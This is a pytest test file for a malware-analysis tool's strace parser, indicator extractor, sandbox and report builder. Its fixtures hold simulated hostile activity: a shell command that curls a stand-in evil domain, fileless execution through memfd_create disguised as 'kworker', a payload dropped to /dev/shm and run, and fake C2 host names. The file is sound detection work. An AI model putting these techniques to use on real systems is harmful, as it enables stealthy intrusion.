"""Faults of the last complete review."""
import io
import os
import zipfile
from pathlib import Path

for k, v in {"DATABASE_URL": "sqlite://", "REDIS_URL": "redis://127.0.0.1:1/0", "SECRET_KEY": "test"}.items():
    os.environ.setdefault(k, v)

from app.services import behavior
from app.services.dynamic import findings, sandbox, strace
from app.services.static_analysis import explain, pipeline, report, report_docx, strings_iocs


def test_a_bracket_inside_a_command_does_not_hide_the_command():
    text = '7 execve("/bin/sh", ["sh", "-c", "--", "if [ -f /etc/x ]; then curl http://hidden.evil-domain.test/a; fi"], 0x7ff /* 3 vars */) = 0\n'
    e = strace.parse(text)["events"][0]
    assert "curl http://hidden.evil-domain.test/a" in e["detail"]
    odd = '7 execve("/tmp/a[1]", ["/tmp/a[1]", "say \\"]\\" now", "end"], 0x7ff /* 3 vars */) = 0\n'
    e = strace.parse(odd)["events"][0]
    assert e["target"] == "/tmp/a[1]" and e["detail"].endswith("end")


def test_a_program_that_exists_only_in_memory_has_a_name():
    text = '7 memfd_create("kworker", MFD_CLOEXEC) = 3\n7 execveat(3, "", ["kworker", "x"], 0x7ff /* 3 vars */, AT_EMPTY_PATH) = 0\n'
    e = strace.parse(text)["events"][-1]
    assert e["act"] == "run a program that exists only in memory" and e["target"] == "memory:kworker" and behavior.event_techniques(e) == ["T1620"]
    text = '7 memfd_create("kw", 0) = 3\n7 execve("/proc/self/fd/3", ["kw"], 0x7ff /* 3 vars */) = 0\n'
    assert strace.parse(text)["events"][-1]["target"] == "memory:kw"


def test_the_name_servers_of_the_user_are_no_indicators():
    text = "7 execve(\"/work/a\", [\"a\"], 0x7ff /* 1 vars */) = 0\n"
    got = findings.from_strace(text, {"program": "/work/a", "resolvers": ["203.0.113.53"], "memory": [{"text": "nameserver 203.0.113.53", "address": "0x1"}, {"text": "server 198.51.100.7", "address": "0x2"}, {"text": "de.org", "address": "0x3"}]})
    assert [x["value"] for x in got["indicators"]] == ["198.51.100.7"]


def test_the_common_drop_folders_can_run_programs_in_the_box():
    c = " ".join(sandbox.command("x"))
    assert all(f"{p}:rw,exec,nosuid,nodev" in c for p in ("/work", "/tmp", "/var/tmp", "/dev/shm")) and "--read-only" in c and "--network none" in c


def test_host_names_without_http_are_listed():
    yes = ["www.evil-site.ru", "dev.c2-panel.ru", "updates.badhost-test.net", "evil-domain.ru", "c2.panel.evil.io", "abcdefgh.onion"]
    no = ["java.net", "system.net", "a.pl", "java.io", "foo.dll", "www.microsoft.com", "numpy.org", "de.org", "1.2.3.com", "Foo.Bar.com", "config.in", "hello world.com"]
    got = strings_iocs.find_iocs({"ascii": yes + no, "utf16": []})["hosts"]
    assert got == yes


def _zip(password_flag=False):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("a.txt", "x" * 40)
    raw = bytearray(buf.getvalue())
    if password_flag:
        raw[6] |= 1
        raw[raw.index(b"PK\x01\x02") + 8] |= 1
    return bytes(raw)


def test_a_locked_archive_is_never_quiet():
    st = pipeline.analyze("1", "a.zip", "zip", _zip(True))
    assert "NOT checked" in explain.explain(st)["reasons_en"][0]
    from docx import Document

    d = Document(io.BytesIO(report_docx.build_experiment([("a.zip", st)])))
    text = "\n".join([p.text for p in d.paragraphs] + [c.text for t in d.tables for row in t.rows for c in row.cells])
    assert "NOT checked" in text and "NOT fully checked" in text
    assert explain.not_read(pipeline.analyze("1", "a.zip", "zip", _zip())) is None


def test_the_report_of_a_sample_that_ran_does_not_say_it_never_ran():
    st = pipeline.analyze("1", "a.zip", "zip", _zip())
    found = {"notes": [], "caution": "c", "how": "ran", "events": [], "counts": {}, "indicators": [], "odd_memory": [], "files_left": [], "engine": "strace"}
    b = {"techniques": [{"id": "T1053.003", "name": "Cron", "level": "seen", "evidence": []}], "meaning": "", "hidden": [], "actions": {"now": [], "watch": []}, "timeline": [], "steps": []}
    ev = {"items": [{"id": "1", "kind": "sandbox", "name": "s", "sha256": "", "size_bytes": 1, "findings": found}], "links": []}
    ex = report.build_report({"filename": "a"}, st, ev, b)["sections"]["10_plain_explanation"]
    assert "not run" not in ex["caution_en"] and any("Cron (T1053.003)" in x for x in ex["reasons_en"])
    assert "not run" in report.build_report({"filename": "a"}, st)["sections"]["10_plain_explanation"]["caution_en"]


def test_the_window_shows_the_light_first():
    js = (Path(__file__).resolve().parents[2] / "desktop" / "ui" / "app.js").read_text(encoding="utf-8")
    o = js[js.index("function Overview()"):]
    assert o.index('"Verdict"') < o.index('"Sample"')


def test_the_closed_recorder_still_finds_the_start_and_shell_addresses_are_listed():
    text = ('7 execve(0x7ffd00001000, 0x7ffd00002000, 0x7ffd00003000) = 0\n7 openat(AT_FDCWD, "/dev/shm/upd", O_WRONLY|O_CREAT, 0666) = 3\n'
            '8 execve("/dev/shm/upd", ["upd"], 0x1 /* 1 vars */) = 0\n9 execve("/bin/sh", ["sh", "-c", "if [ -f x ]; then curl http://hidden.evil-domain.test/a; fi"], 0x1 /* 1 vars */) = 0\n')
    got = findings.from_strace(text, {"program": "/work/drop"})
    assert got["events"][0]["act"] == "start the sample" and got["how"] == "ran in the sandbox"
    assert [e["act"] for e in got["events"] if e["target"] == "/dev/shm/upd"][-1] == "run a file it wrote"
    assert "http://hidden.evil-domain.test/a" in [x["value"] for x in got["indicators"]]


def test_a_file_name_cannot_pretend_to_be_memory():
    text = '7 openat(AT_FDCWD, "memory:x", O_WRONLY|O_CREAT, 0700) = 3\n7 execve("memory:x", ["x"], 0x1 /* 1 vars */) = 0\n'
    assert strace.parse(text)["events"][-1]["act"] == "run a file it wrote"


def test_only_files_that_were_not_read_are_counted(monkeypatch):
    from app.services.static_analysis import ecosystem

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for i in range(70):
            z.writestr(f"{i}.txt", "x" * 100)
    monkeypatch.setattr(ecosystem, "MAX_TOTAL_BYTES", 1000)
    st = pipeline.analyze("1", "a.zip", "zip", buf.getvalue())
    assert st["graph"]["unread"] == 60 and explain.not_read(st)[0].startswith("60 file(s)")
    st["graph"].update(unread=0, truncated=[{"reason": "node_cap", "detail": "indicator"}])
    assert explain.not_read(st) is None


def test_a_mac_program_is_named():
    from app.services.static_analysis import inspector

    got = inspector.inspect("ls", b"\xcf\xfa\xed\xfe" + b"\0" * 200)
    assert got["file_type"]["format"] == "MACHO" and got["verdict"]["light"] == "grey" and "percentage" not in got["verdict"]["caution"]
    assert inspector.inspect("A.class", b"\xca\xfe\xba\xbe\0\0\0\x41" + b"\0" * 200)["file_type"]["format"] != "MACHO"
